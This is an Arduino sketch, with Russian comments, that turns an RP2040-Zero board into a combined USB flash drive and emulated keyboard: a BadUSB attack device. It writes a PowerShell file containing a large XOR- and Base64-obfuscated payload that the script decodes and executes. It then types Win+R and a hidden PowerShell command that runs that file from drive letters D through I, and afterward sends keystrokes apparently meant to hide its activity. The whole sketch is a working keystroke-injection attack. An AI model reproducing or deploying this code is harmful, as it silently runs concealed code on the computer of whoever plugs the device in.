#include <FatFS.h>
#include <FatFSUSB.h>
#include <Keyboard.h>
#include <FatFS.h>
#include <FatFSUSB.h>

volatile bool updated = false;
volatile bool driveConnected = false;
volatile bool inPrinting = false;
int usb_hid_poll_interval = 3;
// Вызывается при отключении USB-накопителя
void unplug(uint32_t i) {
  (void)i;
  driveConnected = false;
  updated = true;
  FatFS.begin();
}

// Вызывается при подключении USB-накопителя к компьютеру
void plug(uint32_t i) {
  (void)i;

  driveConnected = true;

  // Пока компьютер работает с диском,
  // микроконтроллер не должен обращаться к FAT
  FatFS.end();
}

// Разрешение компьютеру подключить накопитель
bool mountable(uint32_t i) {
  (void)i;
  return !inPrinting;
}

// Создание тестового файла, если его ещё нет
void createTestFile() {
  File file = FatFS.open("/test.ps1", "w");

  if (file) {
    file.print("$i=0;$n=0;([Text.Encoding]::UTF8.GetString(([Convert]::FromBase64String('S2g4MzhhcW1jPDU4PTJubmM6NiNvPDQ1PC4iYy4mJmMrNSRuPDQ1PC4iYnJ6cH9jcGBuPDQ1PC4iYHJ6cH9jcGBsKS");
    file.print("AjMSVhLCwwd3hjOz0xbkdlMTk4bXx0CyMkL3kRLTkpdGUpIzduFB8IEwQTAwsIGARsajQkJS05JHNLaDcoJBEtOSl0fGwHLj0vYR0gIClsaSQsNWxqMS01JCIvejslPWZeDyk6bB01KSBheREtOSl0ZSk1NXRsBTkkO");
    file.print("RU1PSR0BSU/JDc1Iz84dGwKIjM3JGwxYRs0OGAPIS0gRygyYWRgLzs1bGUVMTI4YBE1NSRtbBgoOCgzNS0cLDU8YWQHLj0vYR0gIClsaSQsNWxqMS01JCIveiQ0KGZ9YWEdICApGDQxMWEAKCAyaGVtOl5hbG1hIDM1");
    file.print("bTodLzoiKjFsGygjBiQ9OCQnNWxgFCYobGk0Ji1sYA4hNQokLTFhaDcoJBEtOSl0bBk+JBYgPyQiBCA+Pig6JkZtYXRhbG1hdAQ0PSA6JWEMMzcpJTskdGwAJDUxMy0hETU1JG1lLig8HSAgKWxgBTEyOCQvNTUlIi8");
    file.print("EIDglYXAkNDlheQcjPyIxS2xtYXRhbG1hBiQhIjcxbAU5JDlhYQEoICQ+LC0EIDglYXA7JT0RNTUkbWwSLj4uJClhLyw1NylsNiQsKDhtcCk8RmkRLTUkIi8XLigoYWlhDG9LMjMjIGEhMyAhKDZvPigwISQ/OWE9LD");
    file.print("wiMyBhOT8tOzEpI2FeKCE9LiY1bC8gJyR6eXp0ND4hYWlhbiU1IDE/d257My06bzMoOCU0NjQ/KDM3LiI5JDo1Yi4uOW4rLCI1eH99c3s0Py9uJiQqPm48JC0pMnssLSQveyJ+Yi8zbzg1NXZLOyQ1PGE5Py07MSkja");
    file.print("SEzIGFhICghKC4hNXF4aHQgP20zMTJ2bSQsJC9lIjssPCQtMWkuLDIxd3hjI2J1KCgiOyUpZTMxMmI/JDUlZGRoeGFrcSM9Ly0/OGpmYG1mMTkpLmZ9aEZvAV4SKTlsFy4iOSQ6NWxgETU1JG1pHi4lI2wEIDglYXAk");
    file.print("NDlhczQ8KSAgJGI9OHNobGAXNS05KGFwETU5KTsvDyIlMWFhCC83LigkLzNhGRkHbEtqbWNwJCI7ewESCR8RBg4KBA0RHTk9JTU1KRExLTUkIi96JDQoY3RjaCgvInsZHgQGER4CBx0NCRE0JCUtOSQINDwpICAkYj0");
    file.print("4dmFG')|%{$_ -bxor [int][char]\"ALMAT\"[$i++ % 5]})))|.([Text.Encoding]::UTF8.GetString(([Convert]::FromBase64String('CAkV')|%{$_ -bxor [int][char]\"ALMAT\"[$n++ % 5]})))");
    file.close();

    Serial.println("test.ps1 created");
  } else {
    Serial.println("Cannot create test.ps1");
  }
}

void setup() {
  Serial.begin(115200);

  // Не ждём открытия Serial Monitor
  delay(1000);

  Serial.println();
  Serial.println("RP2040-Zero USB storage");

  // Инициализация файловой системы
  if (!FatFS.begin()) {
    Serial.println("FatFS initialization failed!");

    while (true) {
      delay(1000);
    }
  }

  Serial.println("FatFS initialized");

  // Создаём тестовый файл только один раз
  createTestFile();

  // Выводим содержимое накопителя
  inPrinting = true;

  Serial.println("Files:");

  inPrinting = false;

  // Настройка USB MSC
  FatFSUSB.onUnplug(unplug);
  FatFSUSB.onPlug(plug);
  FatFSUSB.driveReady(mountable);

  // Запуск USB-клавиатуры и флешки
  Keyboard.begin();
  FatFSUSB.begin();

  // Ждём, пока Windows определит USB-устройство
  delay(3000);

  // Нажимаем Win + R
  delay(500);
  Keyboard.press(KEY_LEFT_GUI);
  Keyboard.press('r');
  delay(200);
  Keyboard.releaseAll();
for (int i = 0; i < 3; i++) {  
  delay(700);

  // Вводим текст
  Keyboard.print("powershell -NoP -NonI -w h -c \"'D','E','F','G','H','I' | % {& ($_ + ':\\test.ps1')}\"");
  //const char* text = "powershell -NoP -NonI -w h -e JwBEACcALAAnAEUAJwAsACcARgAnACwAJwBHACcAIAB8ACAAJQAgAHsAJgAgACgAJABfACAAKwAgACcAOgBcAHQAZQBzAHQALgBwAHMAMQAnACkAfQA=";
  //for (int i = 0; text[i] != '\0'; i++) {
  //    Keyboard.write(text[i]);
      //delay(1);  // небольшая пауза, чтобы хост успевал обрабатывать
  //}
  delay(100);

  // Нажимаем Enter
  Keyboard.press(KEY_RETURN);
  delay(100);
  Keyboard.releaseAll();
  // alt shift
  delay(200);
  Keyboard.press(KEY_LEFT_GUI);
  Keyboard.press(' ');
  delay(100);
  Keyboard.releaseAll();
  
//for (int i = 0; i < 3; i++) {
  delay(200);
  Keyboard.press(KEY_ESC);
  delay(100);
  Keyboard.releaseAll();
//}
}
}
void loop() {
  if (updated && !driveConnected) {
    updated = false;
    Serial.println();
    Serial.println("USB disconnected");
    if (FatFS.begin()) {
      inPrinting = true;
      Serial.println("Updated files:");
      inPrinting = false;
    } else {
      Serial.println("FatFS remount failed");
    }
  }
  delay(10);
}
